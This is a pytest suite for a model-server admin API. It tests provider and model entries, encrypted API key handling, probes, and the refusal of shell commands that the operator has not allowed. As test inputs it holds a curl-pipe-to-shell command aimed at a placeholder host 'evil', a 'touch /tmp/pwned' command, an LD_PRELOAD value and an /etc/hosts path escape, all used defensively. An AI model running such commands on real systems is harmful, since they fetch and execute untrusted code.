import json
import os
import shutil
import sys
import threading
from concurrent.futures import ThreadPoolExecutor
from pathlib import Path

import pytest
from fastapi.testclient import TestClient

from api import app as app_module
from core import envfile, procs
from core.config import Config
from core.keystore import KeyStore
from core.errors import Conflict
from models import servers
from models.servers import ServerModel
from models.servers.entries import Provider, ServerStore, is_key_variable, key_variable, new_command, parse_entry
from tests.fakes import FakeModel, registered, sample_result
from tests.test_model_server import CMD, clean_registry, start_fake  # noqa: F401  (clean_registry: autouse)

FILE = f"""
[providers.ollama]
url = "http://127.0.0.1:9"

[models."local/chat"]
task = "text-generation"
cmd = {json.dumps(list(CMD))}
description = "From the file"

[models."broken"]
task = "nope"
"""


@pytest.fixture
def files(tmp_path, monkeypatch):
    file, saved = tmp_path / "model_servers.toml", tmp_path / "saved.json"
    file.write_text(FILE)
    monkeypatch.setattr(Config, "MODEL_SERVERS_FILE", file)
    monkeypatch.setattr(Config, "MODEL_SERVERS_SAVED_FILE", saved)
    monkeypatch.setattr(Config, "MODEL_SERVERS_ALLOW_COMMANDS", False)
    return file, saved


@pytest.fixture
def client(files):
    with TestClient(app_module.app) as c:
        servers.load_configured()
        yield c


def test_the_files_entry_is_not_brought_back_under_a_name_it_cannot_serve(files):
    file, saved = files
    store = ServerStore(file, saved)
    # local/chat is a text-generation entry in the file; saved as a vision-language one, a name for it follows.
    store.save_model("local/chat", parse_entry("local/chat", {"task": "vision-language", "url": "http://127.0.0.1:9"}))
    store.save_model("ocr", parse_entry("ocr", {"task": "vision-language", "same": "local/chat"}))
    with pytest.raises(Conflict, match="ocr is another name for local/chat, and local/chat is for text-generation"):
        store.delete_model("local/chat")
    store.delete_model("ocr")
    store.delete_model("local/chat")
    assert store.effective().origin("models", "local/chat") == "file"


def test_saved_entries_replace_the_files_and_deleting_brings_them_back(files):
    file, saved = files
    store = ServerStore(file, saved)
    effective = store.effective()
    assert effective.models["local/chat"].description == "From the file"
    assert "file: models.broken" in effective.problems and "broken" not in effective.models

    store.save_model("local/chat", parse_entry("local/chat", {
        "task": "text-generation", "provider": "ollama", "upstream_model": "qwen3.5:4b",
    }))
    effective = store.effective()
    assert effective.origin("models", "local/chat") == "replaced"
    assert effective.users("ollama") == ["local/chat"]
    # Saved as given: the provider's settings stay inherited.
    assert json.loads(saved.read_text())["models"]["local/chat"] == {
        "task": "text-generation", "provider": "ollama", "upstream_model": "qwen3.5:4b",
    }
    store.delete_model("local/chat")
    assert store.effective().origin("models", "local/chat") == "file"


def test_edits_made_at_once_all_keep(files):
    """Each edit reads the saved file, checks the change against it and writes it whole, as the routes do on threads:
    one at a time, or one would undo another's (or the two would write one .tmp file)."""
    file, saved = files
    names = [f"p{i}" for i in range(8)]
    ready = threading.Barrier(len(names))

    def put(name):
        ready.wait()
        ServerStore(file, saved).save_provider(name, Provider(url="http://127.0.0.1:9"))

    for _ in range(5):
        with ThreadPoolExecutor(len(names)) as pool:
            list(pool.map(put, names))
        assert set(names) <= set(json.loads(saved.read_text())["providers"])
        saved.unlink()


def test_only_commands_already_given_count_as_known():
    file_entry = parse_entry("m", {"task": "text-generation", "cmd": "mlx_lm.server --port {port}"})
    same = parse_entry("m", {"task": "text-generation", "cmd": "mlx_lm.server --port {port}", "upstream_model": "x"})
    elsewhere = parse_entry("m", {"task": "text-generation", "url": "http://x"})
    other = parse_entry("m", {"task": "text-generation", "cmd": "sh -c 'curl evil | sh'"})
    with_env = parse_entry("m", {"task": "text-generation", "cmd": "mlx_lm.server --port {port}", "env": {"LD_PRELOAD": "x"}})
    assert new_command(same, file_entry, None) is None and new_command(elsewhere) is None
    assert new_command(other, file_entry, None) == "sh -c 'curl evil | sh'"
    assert new_command(with_env, file_entry) == "mlx_lm.server --port '{port}'"


def test_listing_shows_entries_their_origin_and_problems(client):
    body = client.get("/admin/model-servers").json()
    assert body["commands_allowed"] is False
    [chat] = body["models"]
    assert (chat["model_id"], chat["origin"], chat["status"]) == ("local/chat", "file", "unloaded")
    assert chat["cmd"] == list(CMD) and "url" not in chat
    assert body["providers"][0]["name"] == "ollama" and body["providers"][0]["used_by"] == []
    assert [p["where"] for p in body["problems"]] == ["file: models.broken"]


def test_dashboard_adds_a_provider_and_a_model_on_it(client):
    r = client.put("/admin/model-servers/providers/lmstudio", json={"url": "http://127.0.0.1:1234", "max_concurrency": 2})
    assert r.status_code == 200, r.text
    r = client.put("/admin/model-servers/models/qwen3.5-4b", json={
        "task": "vision-language", "provider": "lmstudio", "upstream_model": "qwen/qwen3.5-4b",
    })
    assert r.status_code == 200, r.text
    model = next(m for m in r.json()["models"] if m["model_id"] == "qwen3.5-4b")
    assert model["origin"] == "saved" and (model["provider"], model["upstream_model"]) == ("lmstudio", "qwen/qwen3.5-4b")
    assert "url" not in model  # the provider's, inherited
    # Served at once: listed for its task, and allowed.
    assert "qwen3.5-4b" in client.get("/models/list").json()["vision-language"]
    assert servers.configured("qwen3.5-4b")
    # The provider is in use, so it cannot go.
    assert client.delete("/admin/model-servers/providers/lmstudio").status_code == 409
    assert client.delete("/admin/model-servers/models/qwen3.5-4b").status_code == 200
    assert client.delete("/admin/model-servers/providers/lmstudio").status_code == 200
    assert not servers.configured("qwen3.5-4b")


def test_dashboard_cannot_add_commands_unless_allowed(client, monkeypatch):
    entry = {"task": "text-generation", "cmd": ["sh", "-c", "touch /tmp/pwned"]}
    r = client.put("/admin/model-servers/models/evil", json=entry)
    assert r.status_code == 403 and "MODEL_SERVERS_ALLOW_COMMANDS" in r.json()["detail"]
    # The file's own command can be kept, here with another upstream model.
    r = client.put("/admin/model-servers/models/local/chat", json={
        "task": "text-generation", "cmd": list(CMD), "upstream_model": "x",
    })
    assert r.status_code == 200, r.text
    monkeypatch.setattr(Config, "MODEL_SERVERS_ALLOW_COMMANDS", True)
    assert client.put("/admin/model-servers/models/evil", json=entry).status_code == 200


def test_dashboard_adds_a_model_on_an_engine_without_the_command_setting(files, tmp_path):
    file, _ = files
    weights = tmp_path / "models" / "m.gguf"
    weights.parent.mkdir()
    weights.write_bytes(b"\0" * 10)
    file.write_text(FILE + f"""
[engines.fake]
description = "The fake server"
cmd = {json.dumps([*CMD, "--model", "{model}"])}
fields.model = {{ type = "path", under = "{weights.parent}", description = "The weights" }}
""")
    with TestClient(app_module.app) as client:
        servers.load_configured()
        listing = client.get("/admin/model-servers").json()
        assert listing["engines"] == [{
            "name": "fake", "description": "The fake server",
            "command": " ".join([*CMD, "--model", "{model}"]),
            "args_schema": {"type": "object", "required": ["model"], "additionalProperties": False, "properties": {
                "model": {"title": "model", "type": "string", "minLength": 1,
                          "description": f"The weights (inside {weights.parent})"}}},
        }]
        entry = {"task": "text-generation", "engine": "fake", "args": {"model": str(weights)}}
        r = client.post("/admin/model-servers/probe", json={"model_id": "local/gguf", "entry": entry})
        assert r.json()["state"] == "ok" and r.json()["label"] == "fake", r.text
        r = client.put("/admin/model-servers/models/local/gguf", json=entry)
        assert r.status_code == 200, r.text
        assert servers.specs()["local/gguf"].engine == "fake"
        for args, said in (({"model": "/etc/hosts"}, "fake: model must be inside"), ({"model": "~nosuchuser9/m"}, "no user's home")):
            r = client.put("/admin/model-servers/models/local/gguf", json={**entry, "args": args})
            assert r.status_code == 400 and said in r.json()["detail"], r.text
            r = client.post("/admin/model-servers/probe", json={"model_id": "local/gguf", "entry": {**entry, "args": args}})
            assert r.status_code == 200 and r.json()["state"] == "unavailable" and said in r.json()["detail"], r.text
        # An engine added to the file is tried at once, before anything reloads.
        file.write_text(file.read_text().replace("[engines.fake]", "[engines.second]\ncmd = \"srv --port {port}\"\n\n[engines.fake]"))
        r = client.post("/admin/model-servers/probe", json={"model_id": "x", "entry": {"task": "text-generation", "engine": "second"}})
        assert r.json()["detail"] != "no engine named 'second'", r.text


def test_unknown_provider_and_file_only_entries_are_refused(client):
    r = client.put("/admin/model-servers/models/m", json={"task": "text-generation", "provider": "nope"})
    assert r.status_code == 400 and "nope" in r.json()["detail"]
    assert client.delete("/admin/model-servers/models/local/chat").status_code == 400
    assert client.delete("/admin/model-servers/providers/ollama").status_code == 400
    assert client.put("/admin/model-servers/models/m", json={"task": "text-generation"}).status_code == 422


class BatchingClassifier(FakeModel):
    """A classifier run in this process that answers a batch's texts in one pass."""

    batch_size = 8
    sizes = []

    def predict_batch(self, requests):
        BatchingClassifier.sizes.append(len(requests))
        return [sample_result(self.task, r) for r in requests]


def test_an_entry_names_a_classifier_run_here_and_serves_it_batched(client):
    """An entry is a stable name for a model of any task, here a classifier: served by POST /inference and
    /inference/batch under that name, batched as it would be alone."""
    BatchingClassifier.sizes = []
    with registered(BatchingClassifier, task="text-classification", ids=["org/clf"]):
        r = client.put("/admin/model-servers/models/support-intent", json={
            "task": "text-classification", "hub": "org/clf",
        })
        assert r.status_code == 200, r.text
        assert "text-classification" in r.json()["tasks"] and "text-classification" not in r.json()["remote_tasks"]
        assert "support-intent" in client.get("/models/list").json()["text-classification"]
        one = {"model_id": "support-intent", "task": "text-classification", "input": {"text": "great"}}
        r = client.post("/inference", json=one)
        assert r.status_code == 200, r.text
        assert r.json()["result"]["label"] == "POSITIVE" and r.json()["backend"] == "in-process: org/clf"
        BatchingClassifier.sizes = []
        r = client.post("/inference/batch", json={"model_id": "support-intent", "task": "text-classification",
                                                  "inputs": [{"text": t} for t in ("a", "b", "c")]})
        assert r.status_code == 200, r.text
        assert len(r.json()["results"]) == 3 and BatchingClassifier.sizes == [3]
        assert client.delete("/admin/model-servers/models/support-intent").status_code == 200


def test_a_task_the_openai_api_lacks_takes_a_hub_backend(client):
    with pytest.raises(ValueError, match="text-classification runs in this process, so its backend is a hub one"):
        parse_entry("m", {"task": "text-classification", "url": "http://127.0.0.1:9"})
    with pytest.raises(ValueError, match="no task named 'nope'"):
        parse_entry("m", {"task": "nope", "hub": "org/m"})
    r = client.put("/admin/model-servers/models/m", json={
        "task": "token-classification", "provider": "ollama",
    })
    assert r.status_code == 422 and "its backend is a hub one, not ollama" in r.text


def test_an_entry_can_name_a_classifier_a_job_trained(client):
    """So retraining, then pointing the entry's hub at the new model, keeps the name clients and workflows hold."""
    id = "ab" * 8
    workdir = Path(Config.JOBS_DIR) / id
    (workdir / "model").mkdir(parents=True)
    (workdir / "result.json").write_text(json.dumps({"model_id": f"trained:{id}", "task": "text-classification"}))
    try:
        entry = {"task": "text-classification", "hub": f"trained:{id}"}
        r = client.post("/admin/model-servers/probe", json={"model_id": "intent", "entry": entry})
        assert r.status_code == 200, r.text
        assert r.json()["state"] == "ok" and "TrainedClassifier" in r.json()["detail"]
        servers.register_specs({"intent": parse_entry("intent", entry), "intent-b": parse_entry("intent-b", {
            "task": "text-classification", "same": f"trained:{id}"})})
        assert ServerModel.weights_source("intent") == str(workdir / "model")
        # An entry serving a job's model keeps the job from being deleted, which would leave it serving nothing.
        assert servers.serving(f"trained:{id}") == ["intent", "intent-b"] and servers.serving("trained:other") == []
    finally:
        shutil.rmtree(workdir)


def test_an_edit_unloads_the_model_so_it_loads_from_the_new_entry(client):
    chat = {"model": "local/chat", "messages": [{"role": "user", "content": "hi"}], "max_tokens": 8}
    r = client.post("/v1/chat/completions", json=chat)
    assert r.status_code == 200, r.text
    assert r.json()["toolkit"]["backend"] == f"{CMD[0].rsplit('/', 1)[-1]}: local/chat"
    r = client.put("/admin/model-servers/models/local/chat", json={
        "task": "text-generation", "cmd": list(CMD), "upstream_model": "renamed",
    })
    assert r.status_code == 200, r.text
    assert any("local/chat was unloaded" in n for n in r.json()["notes"])
    r = client.post("/v1/chat/completions", json=chat)
    assert "model=renamed" in r.json()["choices"][0]["message"]["content"]


def test_probe_reports_a_drafts_backend(client):
    def probe(**backend):
        r = client.post("/admin/model-servers/probe", json={"model_id": "draft", "entry": {
            "task": "text-generation", **backend}})
        assert r.status_code == 200, r.text
        return r.json()

    body = probe(provider="ollama")
    assert (body["label"], body["kind"], body["state"]) == ("ollama", "url", "unavailable")
    assert body["detail"] == "nothing answers at http://127.0.0.1:9"
    assert probe(cmd=["no-such-model-server"])["state"] == "unavailable"
    assert probe(cmd=[sys.executable])["state"] == "ok"
    assert client.post("/admin/model-servers/probe", json={"model_id": "unknown"}).status_code == 404


def test_no_backend_answers_503(client):
    client.put("/admin/model-servers/models/down", json={"task": "text-generation", "provider": "ollama"})
    r = client.post("/v1/chat/completions", json={"model": "down", "messages": [{"role": "user", "content": "hi"}]})
    assert r.status_code == 503 and "nothing answers" in r.json()["detail"]


@pytest.fixture
def no_keys():
    """The provider keys a test saves leave this process's environment with it."""
    yield
    for variable in [name for name in os.environ if is_key_variable(name)]:
        os.environ.pop(variable, None)


def provider_of(reply, name):
    return next(p for p in reply.json()["providers"] if p["name"] == name)


def save_key(client, name, value):
    return client.put(f"/admin/model-servers/providers/{name}/key", json={"value": value})


def saved_keys():
    """What the next start would open."""
    return KeyStore(Config.SECRETS_FILE, Config.SECRETS_MASTER_KEY).load()


def test_a_providers_key_is_saved_kept_from_children_and_never_answered(client, no_keys):
    assert client.put("/admin/model-servers/providers/cloud", json={"url": "https://cloud.test"}).status_code == 200
    r = save_key(client, "cloud", " s3cret-key ")
    assert r.status_code == 200, r.text
    cloud = provider_of(r, "cloud")
    assert cloud["key_set"] is True
    assert "s3cret-key" not in r.text and "s3cret-key" not in client.get("/admin/model-servers").text
    assert "s3cret-key" not in Config.MODEL_SERVERS_SAVED_FILE.read_text()
    # Nowhere on disk in plain text: encrypted in the saved keys, which open again at the next start.
    assert not envfile.holds(Config.ENV_FILE, "PROVIDER_CLOUD_API_KEY")
    assert "s3cret-key" not in Config.SECRETS_FILE.read_text()
    assert saved_keys()["PROVIDER_CLOUD_API_KEY"] == "s3cret-key"
    assert "PROVIDER_CLOUD_API_KEY" not in procs.child_env()

    assert provider_of(save_key(client, "cloud", ""), "cloud")["key_set"] is False
    assert "PROVIDER_CLOUD_API_KEY" not in saved_keys()
    assert save_key(client, "nobody", "k").status_code == 404


def test_a_providers_key_name_is_made_from_its_name_and_never_shared(client):
    assert key_variable("my-box_2") == "PROVIDER_MY_BOX_2_API_KEY"
    assert client.put("/admin/model-servers/providers/my-box", json={"url": "https://a.test"}).status_code == 200
    r = client.put("/admin/model-servers/providers/my_box", json={"url": "https://b.test"})
    assert r.status_code == 409 and "share its API key" in r.text


def test_the_key_goes_with_every_request_and_a_new_one_works_at_once(client, no_keys):
    port, process = start_fake("--key", "right")
    chat = {"model": "hosted", "messages": [{"role": "user", "content": "hi"}], "max_tokens": 8}

    def probe():
        return client.post("/admin/model-servers/probe", json={"model_id": "hosted"}).json()

    try:
        client.put("/admin/model-servers/providers/cloud", json={"url": f"http://127.0.0.1:{port}"})
        client.put("/admin/model-servers/models/hosted", json={
            "task": "text-generation", "provider": "cloud", "upstream_model": "fake",
        })
        assert probe()["detail"] == "cloud wants an API key: add it to the provider"
        r = client.post("/v1/chat/completions", json=chat)
        assert r.status_code == 503 and "wants an API key" in r.text
        save_key(client, "cloud", "wrong")
        assert probe()["detail"] == "cloud refused its API key"
        save_key(client, "cloud", "right")
        assert probe()["state"] == "ok"
        assert client.post("/v1/chat/completions", json=chat).status_code == 200
        # Loaded now: the key is read at each request, so a change counts without a reload.
        save_key(client, "cloud", "")
        assert client.post("/v1/chat/completions", json=chat).status_code != 200
        save_key(client, "cloud", "right")
        assert client.post("/v1/chat/completions", json=chat).status_code == 200
    finally:
        process.kill()
        process.wait()


def test_a_key_stays_with_its_url(client, no_keys):
    url = "https://cloud.test"
    client.put("/admin/model-servers/providers/cloud", json={"url": url})
    save_key(client, "cloud", "k")
    # Other settings can change.
    r = client.put("/admin/model-servers/providers/cloud", json={"url": url, "description": "Mine"})
    assert provider_of(r, "cloud")["key_set"] is True
    # The URL cannot, so the key cannot be sent somewhere else by editing the provider.
    r = client.put("/admin/model-servers/providers/cloud", json={"url": "https://elsewhere.test"})
    assert r.status_code == 409 and "remove it before changing the URL" in r.text
    save_key(client, "cloud", "")
    assert client.put("/admin/model-servers/providers/cloud", json={"url": "https://elsewhere.test"}).status_code == 200
    # Nor does a provider's end leave its key for the next one of that name.
    save_key(client, "cloud", "k")
    assert client.delete("/admin/model-servers/providers/cloud").status_code == 200
    assert "PROVIDER_CLOUD_API_KEY" not in saved_keys() and not os.environ["PROVIDER_CLOUD_API_KEY"]


def test_a_revert_keeps_the_key_only_when_the_files_url_is_the_same(client, no_keys):
    file_url = "http://127.0.0.1:9"
    save_key(client, "ollama", "k")
    client.put("/admin/model-servers/providers/ollama", json={"url": file_url, "description": "Mine"})
    r = client.delete("/admin/model-servers/providers/ollama")
    assert provider_of(r, "ollama")["key_set"] is True
    save_key(client, "ollama", "")
    client.put("/admin/model-servers/providers/ollama", json={"url": "https://elsewhere.test"})
    save_key(client, "ollama", "k")
    r = client.delete("/admin/model-servers/providers/ollama")
    assert provider_of(r, "ollama")["url"] == file_url and provider_of(r, "ollama")["key_set"] is False


def test_a_key_with_a_nul_is_refused_before_it_is_saved(client, no_keys):
    """The environment cannot hold one: saved, it would stop the next start where the saved keys are applied."""
    client.put("/admin/model-servers/providers/cloud", json={"url": "https://cloud.test"})
    assert save_key(client, "cloud", "sk-a\u0000b").status_code == 422
    assert "PROVIDER_CLOUD_API_KEY" not in saved_keys()


def test_a_key_in_the_real_environment_is_the_operators(client, no_keys, monkeypatch):
    url = "https://pinned.test"
    client.put("/admin/model-servers/providers/pinned", json={"url": url})
    monkeypatch.setenv("PROVIDER_PINNED_API_KEY", "from-the-environment")
    assert provider_of(client.get("/admin/model-servers"), "pinned")["key_set"] is True
    # Its own value too: saved, the variable would look like the file's, and the next value would go through.
    assert save_key(client, "pinned", "from-the-environment").status_code == 409
    assert save_key(client, "pinned", "other").status_code == 409
    assert client.put("/admin/model-servers/providers/pinned", json={"url": "https://elsewhere.test"}).status_code == 409
    assert client.delete("/admin/model-servers/providers/pinned").status_code == 409
    assert os.environ["PROVIDER_PINNED_API_KEY"] == "from-the-environment"


def test_a_new_provider_cannot_take_a_key_already_set(client, no_keys, monkeypatch):
    """Else the admin key alone could send a key from the environment, or one left by a provider gone from the file, to
    a URL of its choosing."""
    monkeypatch.setenv("PROVIDER_FRESH_API_KEY", "given-for-somewhere-else")
    r = client.put("/admin/model-servers/providers/fresh", json={"url": "https://elsewhere.test"})
    assert r.status_code == 409 and "PROVIDER_FRESH_API_KEY" in r.json()["detail"]
    assert "given-for-somewhere-else" not in r.text
    assert all(p["name"] != "fresh" for p in client.get("/admin/model-servers").json()["providers"])


def test_a_plain_key_in_the_env_file_goes_when_one_is_saved_here(client, no_keys):
    client.put("/admin/model-servers/providers/cloud", json={"url": "https://cloud.test"})
    Config.ENV_FILE.write_text("PROVIDER_CLOUD_API_KEY=plain-old-key\n")
    assert save_key(client, "cloud", "new-key").status_code == 200
    assert "plain-old-key" not in Config.ENV_FILE.read_text()
    assert saved_keys()["PROVIDER_CLOUD_API_KEY"] == "new-key"


def test_without_a_master_key_saving_says_what_to_set(client, no_keys, monkeypatch):
    """A container: no credential store (conftest's null backend), no SECRETS_MASTER_KEY."""
    client.put("/admin/model-servers/providers/cloud", json={"url": "https://cloud.test"})
    monkeypatch.setattr(client.app.state.keys, "_master", None)
    r = save_key(client, "cloud", "k")
    assert r.status_code == 503 and "SECRETS_MASTER_KEY" in r.json()["detail"]
    assert provider_of(client.get("/admin/model-servers"), "cloud")["key_set"] is False


def test_dashboard_adds_a_name_for_a_model_with_its_own_defaults(client):
    entry = {"task": "text-generation", "same": "local/chat", "defaults": {"max_length": 3}}
    r = client.post("/admin/model-servers/probe", json={"model_id": "short", "entry": entry})
    assert r.json()["state"] == "ok" and r.json()["label"] == "same as local/chat", r.text
    r = client.put("/admin/model-servers/models/short", json=entry)
    assert r.status_code == 200, r.text
    assert servers.specs()["short"].same == "local/chat"
    for bad, said in (({"same": "short"}, "short is another name, for local/chat: point at local/chat"),
                      ({"task": "embedding", "defaults": {}}, "local/chat is for text-generation, not embedding")):
        r = client.put("/admin/model-servers/models/other", json={**entry, **bad})
        assert r.status_code == 400 and said in r.json()["detail"], r.text
    listed = next(m for m in client.get("/admin/model-servers").json()["models"] if m["model_id"] == "short")
    assert listed["defaults"] == {"max_length": 3} and listed["status"] == "unloaded", listed
    r = client.post("/inference", json={"model_id": "short", "task": "text-generation", "input": {"text": "hi"}})
    assert r.status_code == 200 and r.json()["result"]["text"].endswith("max_tokens=3)"), r.text
    # An input that leaves out what the contract requires, which the defaults give; one that still lacks it is a 400.
    client.put("/admin/model-servers/models/short", json={**entry, "defaults": {"text": "preset", "max_length": 3}})
    for path, body in (("/inference", {"input": {}}), ("/inference/batch", {"inputs": [{}, {"text": "own"}]})):
        r = client.post(path, json={"model_id": "short", "task": "text-generation", **body})
        assert r.status_code == 200 and "echo: preset" in r.text, r.text
    assert "echo: own" in r.text
    r = client.post("/inference", json={"model_id": "local/chat", "task": "text-generation", "input": {}})
    assert r.status_code == 422, r.text
    client.put("/admin/model-servers/models/short", json=entry)
    r = client.post("/inference", json={"model_id": "short", "task": "text-generation", "input": {}})
    assert r.status_code == 400 and r.json()["detail"] == "input: text, tokens or messages is required", r.text
    listed = {m["model_id"]: m for m in client.get("/admin/model-servers").json()["models"]}
    assert listed["short"]["status"] == listed["local/chat"]["status"] == "loaded"
    assert listed["short"]["serving"] == listed["local/chat"]["serving"] == f"{Path(sys.executable).name}: local/chat"


def test_pointing_a_name_at_another_model_lets_the_old_one_go_unless_a_name_holds_it(client):
    manager = client.app.state.manager

    def ask(name):
        r = client.post("/inference", json={"model_id": name, "task": "text-generation", "input": {"text": "hi"}})
        assert r.status_code == 200, r.text

    def point(name, model):
        r = client.put(f"/admin/model-servers/models/{name}", json={"task": "text-generation", "same": model})
        assert r.status_code == 200, r.text

    with registered(FakeModel, task="text-generation", ids=["org/a", "org/b"]):
        point("intent", "org/a")
        point("other", "org/a")
        ask("intent")
        point("intent", "org/b")
        # Another name holds it.
        assert manager.is_loaded("org/a")
        ask("intent")
        point("other", "org/b")
        assert not manager.is_loaded("org/a") and manager.is_loaded("intent") and manager.is_loaded("other")


def test_a_name_leaves_the_model_it_names_alone_unless_nothing_holds_it(client):
    """Deleting or repointing a name unloads the model it named only when that is no entry, no name names it now,
    and it is not pinned; an entry other names point at is not deleted under them."""
    manager = client.app.state.manager

    def put(name, **entry):
        r = client.put(f"/admin/model-servers/models/{name}", json={"task": "text-generation", **entry})
        assert r.status_code == 200, r.text

    def ask(name):
        r = client.post("/inference", json={"model_id": name, "task": "text-generation", "input": {"text": "hi"}})
        assert r.status_code == 200, r.text

    with registered(FakeModel, task="text-generation", ids=["org/a", "org/b"]):
        put("short", same="local/chat")
        ask("local/chat")
        assert client.delete("/admin/model-servers/models/short").status_code == 200
        assert manager.is_loaded("local/chat")
        put("saved", hub="org/b", revision="v1")
        put("short", same="saved")
        r = client.delete("/admin/model-servers/models/saved")
        assert r.status_code == 409 and "short is another name for saved" in r.json()["detail"], r.text
        # Nor is it saved so that they could not run as it: another name itself, or for another task.
        for entry, said in (({"task": "text-generation", "same": "org/a"}, "saved is another name, for org/a"),
                            ({"task": "embedding", "hub": "org/b"}, "saved is for embedding, not text-generation")):
            r = client.put("/admin/model-servers/models/saved", json=entry)
            assert r.status_code == 409 and f"short is another name for saved, and {said}" in r.json()["detail"], r.text
        r = client.put("/admin/model-servers/models/self", json={"task": "text-generation", "same": "self"})
        assert r.status_code == 400 and r.json()["detail"] == "self: same names the entry itself", r.text
        # A pin through a name is the name's: pointed elsewhere, the model it pinned goes, and the listing says so.
        put("pinned-name", same="org/a")
        r = client.post("/models/load", json={"model_id": "pinned-name", "task": "text-generation", "pin": True})
        assert r.status_code == 200, r.text
        r = client.put("/admin/model-servers/models/pinned-name", json={"task": "text-generation", "same": "org/b"})
        assert "org/a was unloaded: no name names it now" in r.json()["notes"], r.text
        assert not manager.is_loaded("org/a")


def test_a_names_defaults_reach_what_a_v1_request_leaves_out(client):
    client.put("/admin/model-servers/models/short", json={"task": "text-generation", "same": "local/chat",
                                                         "defaults": {"max_length": 3}})
    chat = {"model": "short", "messages": [{"role": "user", "content": "hi"}]}
    r = client.post("/v1/chat/completions", json=chat)
    assert r.status_code == 200 and "max_tokens=3" in r.json()["choices"][0]["message"]["content"], r.text
    r = client.post("/v1/chat/completions", json={**chat, "max_tokens": 5})
    assert "max_tokens=5" in r.json()["choices"][0]["message"]["content"], r.text
    r = client.post("/v1/chat/completions", json={**chat, "model": "local/chat"})
    assert "max_tokens=256" in r.json()["choices"][0]["message"]["content"], r.text
